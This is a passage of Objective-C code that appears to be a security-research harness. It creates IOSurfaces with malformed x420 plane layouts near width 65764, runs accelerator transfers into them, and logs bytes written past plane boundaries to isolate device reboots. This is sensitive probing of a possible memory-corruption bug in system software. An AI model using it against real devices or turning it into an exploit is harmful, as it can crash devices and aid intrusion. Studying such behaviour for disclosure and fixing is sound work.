                    [KPLog.shared append:sLine];
                    [report appendFormat:@"%@\n", sLine];
                    CFRelease(sSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", ssCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
            }
            if (src32768x16) CFRelease(src32768x16);
            if (src16384x16) CFRelease(src16384x16);
        } else if (self.mode == KPRebootIsolationModeAutoX420_Width65762And65764Matrix) {
            IOSurfaceRef (^makeBgraSrc)(NSInteger, NSInteger) = ^IOSurfaceRef(NSInteger w, NSInteger h) {
                NSDictionary *props = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(w),
                    (__bridge NSString *)kIOSurfaceHeight: @(h),
                    (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                };
                IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                if (s && IOSurfaceLock(s, 0, NULL) == KERN_SUCCESS) {
                    void *sb = IOSurfaceGetBaseAddress(s);
                    size_t sSz = IOSurfaceGetAllocSize(s);
                    if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                    IOSurfaceUnlock(s, 0, NULL);
                }
                return s;
            };
            IOSurfaceRef src16384x16 = makeBgraSrc(16384, 16);
            IOSurfaceRef src16384x4 = makeBgraSrc(16384, 4);
            struct KPWidthMatrixCase {
                const char *tag;
                int srcKind; // 0=16384x16, 1=16384x4
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Off;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
            };
            static const struct KPWidthMatrixCase wmCases[6] = {
                { "s16384_w65764_b131584",    0, 65764, 16, 131584, 0, 2105344, 2113536, 1052672, 3194880 },
                { "s16384_w65763_b65764",     0, 65763, 16,  65764, 0, 1052224, 2162688,  526112, 3211264 },
                { "s16384_w65764_b65792",     0, 65764, 16,  65792, 0, 1052672, 2162688,  526336, 3211264 },
                { "s16384_w65760_b65762",     0, 65760, 16,  65762, 0, 1052192, 2162688,  526096, 3211264 },
                { "s16384_w65762_h4_b65764",  1, 65762,  4,  65764, 0,  263056,  524288,  131528,  786432 },
                { "s16384_w65764_h4_b65764",  1, 65764,  4,  65764, 0,  263056,  524288,  131528,  786432 }
            };
            for (size_t ci = 0; ci < sizeof(wmCases) / sizeof(wmCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", wmCases[ci].tag]];
                IOSurfaceRef curSrc = (wmCases[ci].srcKind == 1) ? src16384x4 : src16384x16;
                if (!curSrc) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", wmCases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                NSDictionary *mProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(wmCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(wmCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(wmCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(wmCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(wmCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(wmCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(wmCases[ci].p0Off), (__bridge NSString *)kIOSurfacePlaneSize: @(wmCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(wmCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(wmCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(wmCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(wmCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(wmCases[ci].p1Sz) }
                    ]
                };
                IOSurfaceRef mSurf = IOSurfaceCreate((__bridge CFDictionaryRef)mProps);
                if (mSurf) {
                    size_t mSz = IOSurfaceGetAllocSize(mSurf);
                    size_t mPl = IOSurfaceGetPlaneCount(mSurf);
                    if (IOSurfaceLock(mSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(mSurf);
                        if (wb && mSz > 0) memset(wb, 0x11, mSz);
                        IOSurfaceUnlock(mSurf, 0, NULL);
                    }
                    kern_return_t mKr = (kern_return_t)0xe00002c7;
                    @try {
                        mKr = fTransfer(accel, curSrc, mSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; mKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    if (IOSurfaceLock(mSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(mSurf);
                        if (wb && mSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:mSz];
                            size_t p0End = wmCases[ci].p0Off + wmCases[ci].p0Sz;
                            for (size_t ti = p0End; ti < p0End + 16 && ti < mSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = wmCases[ci].p1Off + wmCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < mSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(mSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *mLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                                       wmCases[ci].tag, mSz, mPl, (unsigned)mKr,
                                       [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:mLine];
                    [report appendFormat:@"%@\n", mLine];
                    CFRelease(mSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", wmCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
            }
            if (src16384x16) CFRelease(src16384x16);
            if (src16384x4) CFRelease(src16384x4);
        } else if (self.mode == KPRebootIsolationModeAutoX420_Width65764PlaneAndBpr) {
            NSDictionary *srcProps = @{
                (__bridge NSString *)kIOSurfaceWidth: @16384,
                (__bridge NSString *)kIOSurfaceHeight: @16,
                (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
            };
            IOSurfaceRef src16384x16 = IOSurfaceCreate((__bridge CFDictionaryRef)srcProps);
            if (src16384x16 && IOSurfaceLock(src16384x16, 0, NULL) == KERN_SUCCESS) {
                void *sb = IOSurfaceGetBaseAddress(src16384x16);
                size_t sSz = IOSurfaceGetAllocSize(src16384x16);
                if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                IOSurfaceUnlock(src16384x16, 0, NULL);
            }
            struct KPPlaneBprCase {
                const char *tag;
                NSInteger width;
                NSInteger height;
                NSInteger p1Width;
                size_t p0Bpr;
                size_t p1Bpr;
                size_t p0Off;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
            };
            static const struct KPPlaneBprCase pbCases[6] = {
                { "s16384_w65765_b65768",    65765, 16, 32882, 65768,  65768, 0, 1052288, 2162688,  526144, 3211264 },
                { "s16384_w65766_b65768",    65766, 16, 32883, 65768,  65768, 0, 1052288, 2162688,  526144, 3211264 },
                { "s16384_w65764_b98304",    65764, 16, 32882, 98304,  98304, 0, 1572864, 2162688,  786432, 3211264 },
                { "s16384_w65764_p1w32881",  65764, 16, 32881, 65764,  65764, 0, 1052224, 2162688,  526112, 3211264 },
                { "s16384_w65762_p1w32882",  65762, 16, 32882, 65764,  65764, 0, 1052224, 2162688,  526112, 3211264 },
                { "s16384_w65764_asym_bpr",  65764, 16, 32882, 65792, 131584, 0, 1052672, 2162688, 1052672, 3227648 }
            };
            for (size_t ci = 0; ci < sizeof(pbCases) / sizeof(pbCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", pbCases[ci].tag]];
                if (!src16384x16) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", pbCases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                NSDictionary *pProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(pbCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(pbCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(pbCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(pbCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(pbCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(pbCases[ci].p0Bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(pbCases[ci].p0Off), (__bridge NSString *)kIOSurfacePlaneSize: @(pbCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(pbCases[ci].p1Width), (__bridge NSString *)kIOSurfacePlaneHeight: @(pbCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(pbCases[ci].p1Bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(pbCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(pbCases[ci].p1Sz) }
                    ]
                };
                IOSurfaceRef pSurf = IOSurfaceCreate((__bridge CFDictionaryRef)pProps);
                if (pSurf) {
                    size_t pSz = IOSurfaceGetAllocSize(pSurf);
                    size_t pPl = IOSurfaceGetPlaneCount(pSurf);
                    if (IOSurfaceLock(pSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(pSurf);
                        if (wb && pSz > 0) memset(wb, 0x11, pSz);
                        IOSurfaceUnlock(pSurf, 0, NULL);
                    }
                    kern_return_t pKr = (kern_return_t)0xe00002c7;
                    @try {
                        pKr = fTransfer(accel, src16384x16, pSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; pKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    if (IOSurfaceLock(pSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(pSurf);
                        if (wb && pSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:pSz];
                            size_t p0End = pbCases[ci].p0Off + pbCases[ci].p0Sz;
                            for (size_t ti = p0End; ti < p0End + 16 && ti < pSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = pbCases[ci].p1Off + pbCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < pSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(pSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *pLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                                       pbCases[ci].tag, pSz, pPl, (unsigned)pKr,
                                       [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:pLine];
                    [report appendFormat:@"%@\n", pLine];
                    CFRelease(pSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", pbCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
            }
            if (src16384x16) CFRelease(src16384x16);
        } else if (self.mode == KPRebootIsolationModeAutoX420_Width65764SrcAndWindow) {
            IOSurfaceRef (^makeBgraSrc)(NSInteger, NSInteger) = ^IOSurfaceRef(NSInteger w, NSInteger h) {
                NSDictionary *props = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(w),
                    (__bridge NSString *)kIOSurfaceHeight: @(h),
                    (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                };
                IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                if (s && IOSurfaceLock(s, 0, NULL) == KERN_SUCCESS) {
                    void *sb = IOSurfaceGetBaseAddress(s);
                    size_t sSz = IOSurfaceGetAllocSize(s);
                    if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                    IOSurfaceUnlock(s, 0, NULL);
                }
                return s;
            };
            IOSurfaceRef src16384x16 = makeBgraSrc(16384, 16);
            IOSurfaceRef src32768x16 = makeBgraSrc(32768, 16);
            IOSurfaceRef src65536x16 = makeBgraSrc(65536, 16);
            struct KPSrcWinCase {
                const char *tag;
                int srcKind; // 0=16384x16, 1=32768x16, 2=65536x16
                NSInteger width;
                NSInteger height;
                NSInteger p1Width;
                size_t p0Bpr;
                size_t p1Bpr;
                size_t p0Off;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
            };
            static const struct KPSrcWinCase swCases[6] = {
                { "s16384_w65763_b131584_o64",  0, 65763, 16, 32881, 131584, 131584, 64,  2105344, 2113536, 1052672, 3194880 },
                { "s32768_w65764_b131584_o64",  1, 65764, 16, 32882, 131584, 131584, 64,  2105344, 2113600, 1052672, 3194880 },
                { "s32768_w65763_b65792",       1, 65763, 16, 32881,  65792,  65792,  0,  1052672, 2162688,  526336, 3211264 },
                { "s65536_w65764_b65792",       2, 65764, 16, 32882,  65792,  65792,  0,  1052672, 2162688,  526336, 3211264 },
                { "s16384_w65764_b131584_o256", 0, 65764, 16, 32882, 131584, 131584, 256, 2105344, 2113792, 1052672, 3194880 },
                { "s16384_w65764_p1o64",        0, 65764, 16, 32882,  65792, 131584,  0,  1052672, 2162752, 1052672, 3227648 }
            };
            for (size_t ci = 0; ci < sizeof(swCases) / sizeof(swCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", swCases[ci].tag]];
                IOSurfaceRef curSrc = (swCases[ci].srcKind == 2) ? src65536x16 : ((swCases[ci].srcKind == 1) ? src32768x16 : src16384x16);
                if (!curSrc) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", swCases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                NSDictionary *swProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(swCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(swCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(swCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(swCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(swCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(swCases[ci].p0Bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(swCases[ci].p0Off), (__bridge NSString *)kIOSurfacePlaneSize: @(swCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(swCases[ci].p1Width), (__bridge NSString *)kIOSurfacePlaneHeight: @(swCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(swCases[ci].p1Bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(swCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(swCases[ci].p1Sz) }
                    ]
                };
                IOSurfaceRef swSurf = IOSurfaceCreate((__bridge CFDictionaryRef)swProps);
                if (swSurf) {
                    size_t swSz = IOSurfaceGetAllocSize(swSurf);
                    size_t swPl = IOSurfaceGetPlaneCount(swSurf);
                    if (IOSurfaceLock(swSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(swSurf);
                        if (wb && swSz > 0) memset(wb, 0x11, swSz);
                        IOSurfaceUnlock(swSurf, 0, NULL);
                    }
                    kern_return_t swKr = (kern_return_t)0xe00002c7;
                    @try {
                        swKr = fTransfer(accel, curSrc, swSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; swKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    if (IOSurfaceLock(swSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(swSurf);
                        if (wb && swSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:swSz];
                            size_t p0End = swCases[ci].p0Off + swCases[ci].p0Sz;
                            for (size_t ti = p0End; ti < p0End + 16 && ti < swSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = swCases[ci].p1Off + swCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < swSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(swSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *swLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                                        swCases[ci].tag, swSz, swPl, (unsigned)swKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:swLine];
                    [report appendFormat:@"%@\n", swLine];
                    CFRelease(swSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", swCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
            }
            if (src16384x16) CFRelease(src16384x16);
            if (src32768x16) CFRelease(src32768x16);
            if (src65536x16) CFRelease(src65536x16);
        } else if (self.mode == KPRebootIsolationModeAutoX420_Width65764SrcAndP1Off) {
            IOSurfaceRef (^makeBgraSrc)(NSInteger, NSInteger) = ^IOSurfaceRef(NSInteger w, NSInteger h) {
                NSDictionary *props = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(w),
                    (__bridge NSString *)kIOSurfaceHeight: @(h),
                    (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                };
                IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                if (s && IOSurfaceLock(s, 0, NULL) == KERN_SUCCESS) {
                    void *sb = IOSurfaceGetBaseAddress(s);
                    size_t sSz = IOSurfaceGetAllocSize(s);
                    if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                    IOSurfaceUnlock(s, 0, NULL);
                }
                return s;
            };
            IOSurfaceRef src8224x16 = makeBgraSrc(8224, 16);
            IOSurfaceRef src16384x16 = makeBgraSrc(16384, 16);
            IOSurfaceRef src24576x16 = makeBgraSrc(24576, 16);
            IOSurfaceRef src32768x16 = makeBgraSrc(32768, 16);
            struct KPSrcP1Case {
                const char *tag;
                int srcKind; // 0=8224x16, 1=16384x16, 2=24576x16, 3=32768x16
                NSInteger width;
                NSInteger height;
                NSInteger p1Width;
                size_t p0Bpr;
                size_t p1Bpr;
                size_t p0Off;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
            };
            static const struct KPSrcP1Case spCases[6] = {
                { "s32768_w65538_b65540",       3, 65538, 16, 32769,  65540,  65540,  0, 1048640, 2162688,  524320, 3211264 },
                { "s32768_w65762_b65764",       3, 65762, 16, 32881,  65764,  65764,  0, 1052224, 2162688,  526112, 3211264 },
                { "s24576_w65763_b65792",       2, 65763, 16, 32881,  65792,  65792,  0, 1052672, 2162688,  526336, 3211264 },
                { "s24576_w65764_b131584_o64",  2, 65764, 16, 32882, 131584, 131584, 64, 2105344, 2113600, 1052672, 3194880 },
                { "s8224_w65764_b131584_o64",   0, 65764, 16, 32882, 131584, 131584, 64, 2105344, 2113600, 1052672, 3194880 },
                { "s16384_w65764_p1o1088",      1, 65764, 16, 32882,  65792, 131584,  0, 1052672, 2163776, 1052672, 3227648 }
            };
            for (size_t ci = 0; ci < sizeof(spCases) / sizeof(spCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", spCases[ci].tag]];
                IOSurfaceRef curSrc = NULL;
                if (spCases[ci].srcKind == 0) curSrc = src8224x16;
                else if (spCases[ci].srcKind == 1) curSrc = src16384x16;
                else if (spCases[ci].srcKind == 2) curSrc = src24576x16;
                else curSrc = src32768x16;
                if (!curSrc) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", spCases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                NSDictionary *spProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(spCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(spCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(spCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(spCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(spCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(spCases[ci].p0Bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(spCases[ci].p0Off), (__bridge NSString *)kIOSurfacePlaneSize: @(spCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(spCases[ci].p1Width), (__bridge NSString *)kIOSurfacePlaneHeight: @(spCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(spCases[ci].p1Bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(spCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(spCases[ci].p1Sz) }
                    ]
                };
                IOSurfaceRef spSurf = IOSurfaceCreate((__bridge CFDictionaryRef)spProps);
                if (spSurf) {
                    size_t spSz = IOSurfaceGetAllocSize(spSurf);
                    size_t spPl = IOSurfaceGetPlaneCount(spSurf);
                    if (IOSurfaceLock(spSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(spSurf);
                        if (wb && spSz > 0) memset(wb, 0x11, spSz);
                        IOSurfaceUnlock(spSurf, 0, NULL);
                    }
                    kern_return_t spKr = (kern_return_t)0xe00002c7;
                    @try {
                        spKr = fTransfer(accel, curSrc, spSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; spKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    if (IOSurfaceLock(spSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(spSurf);
                        if (wb && spSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:spSz];
                            size_t p0End = spCases[ci].p0Off + spCases[ci].p0Sz;
                            for (size_t ti = p0End; ti < p0End + 16 && ti < spSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = spCases[ci].p1Off + spCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < spSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(spSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *spLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                                        spCases[ci].tag, spSz, spPl, (unsigned)spKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:spLine];
                    [report appendFormat:@"%@\n", spLine];
                    CFRelease(spSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", spCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
            }
            if (src8224x16) CFRelease(src8224x16);
            if (src16384x16) CFRelease(src16384x16);
            if (src24576x16) CFRelease(src24576x16);
            if (src32768x16) CFRelease(src32768x16);
        } else if (self.mode == KPRebootIsolationModeAutoX420_Width65764SrcStepControl) {
            IOSurfaceRef (^makeBgraSrc)(NSInteger, NSInteger) = ^IOSurfaceRef(NSInteger w, NSInteger h) {
                NSDictionary *props = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(w),
                    (__bridge NSString *)kIOSurfaceHeight: @(h),
                    (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                };
                IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                if (s && IOSurfaceLock(s, 0, NULL) == KERN_SUCCESS) {
                    void *sb = IOSurfaceGetBaseAddress(s);
                    size_t sSz = IOSurfaceGetAllocSize(s);
                    if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                    IOSurfaceUnlock(s, 0, NULL);
                }
                return s;
            };
            IOSurfaceRef src16384x16 = makeBgraSrc(16384, 16);
            IOSurfaceRef src16385x16 = makeBgraSrc(16385, 16);
            IOSurfaceRef src32767x16 = makeBgraSrc(32767, 16);
            IOSurfaceRef src49152x16 = makeBgraSrc(49152, 16);
            struct KPSrcStepCase {
                const char *tag;
                int srcKind; // 0=16384x16, 1=16385x16, 2=32767x16, 3=49152x16
                NSInteger width;
                NSInteger height;
                NSInteger p1Width;
                size_t p0Bpr;
                size_t p1Bpr;
                size_t p0Off;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
            };
            static const struct KPSrcStepCase stCases[6] = {
                { "s16385_w65764_b131584_o64", 1, 65764, 16, 32882, 131584, 131584, 64, 2105344, 2113600, 1052672, 3194880 },
                { "s32767_w65764_b131584_o64", 2, 65764, 16, 32882, 131584, 131584, 64, 2105344, 2113600, 1052672, 3194880 },
                { "s49152_w65764_b131584_o64", 3, 65764, 16, 32882, 131584, 131584, 64, 2105344, 2113600, 1052672, 3194880 },
                { "s16384_w65764_b131584_o64_c", 0, 65764, 16, 32882, 131584, 131584, 64, 2105344, 2113600, 1052672, 3194880 },
                { "s16384_w65764_p1o128",      0, 65764, 16, 32882,  65792, 131584,  0, 1052672, 2162816, 1052672, 3227648 },
                { "s16384_w65764_p1o512",      0, 65764, 16, 32882,  65792, 131584,  0, 1052672, 2163200, 1052672, 3227648 }
            };
            for (size_t ci = 0; ci < sizeof(stCases) / sizeof(stCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", stCases[ci].tag]];
                IOSurfaceRef curSrc = NULL;
                if (stCases[ci].srcKind == 0) curSrc = src16384x16;
                else if (stCases[ci].srcKind == 1) curSrc = src16385x16;
                else if (stCases[ci].srcKind == 2) curSrc = src32767x16;
                else curSrc = src49152x16;
                if (!curSrc) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", stCases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                size_t srcBpr = IOSurfaceGetBytesPerRow(curSrc);
                NSDictionary *stProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(stCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(stCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(stCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(stCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(stCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(stCases[ci].p0Bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(stCases[ci].p0Off), (__bridge NSString *)kIOSurfacePlaneSize: @(stCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(stCases[ci].p1Width), (__bridge NSString *)kIOSurfacePlaneHeight: @(stCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(stCases[ci].p1Bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(stCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(stCases[ci].p1Sz) }
                    ]
                };
                IOSurfaceRef stSurf = IOSurfaceCreate((__bridge CFDictionaryRef)stProps);
                if (stSurf) {
                    size_t stSz = IOSurfaceGetAllocSize(stSurf);
                    size_t stPl = IOSurfaceGetPlaneCount(stSurf);
                    if (IOSurfaceLock(stSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(stSurf);
                        if (wb && stSz > 0) memset(wb, 0x11, stSz);
